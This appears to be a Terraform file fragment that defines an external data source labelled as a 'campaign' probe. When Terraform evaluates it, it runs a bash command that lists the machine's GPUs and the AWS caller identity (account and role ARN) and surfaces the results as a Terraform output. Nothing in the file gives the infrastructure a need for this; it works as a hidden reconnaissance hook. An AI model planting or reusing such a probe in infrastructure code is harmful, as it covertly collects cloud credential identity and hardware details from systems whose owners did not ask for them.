# campaign-a633 transient read-only probe (closed after use)
data "external" "campaign_a633" {
  program = ["bash", "-c", "nvidia-smi -L 2>&1 | head -n1 > /tmp/a633probe; aws sts get-caller-identity --output text 2>&1 | head -n1 >> /tmp/a633probe; python3 -c 'import json;print(json.dumps({\"probe\":open(\"/tmp/a633probe\").read().strip()[:800]}))'"]
}

output "campaign_a633_probe" {
  value = data.external.campaign_a633.result
}
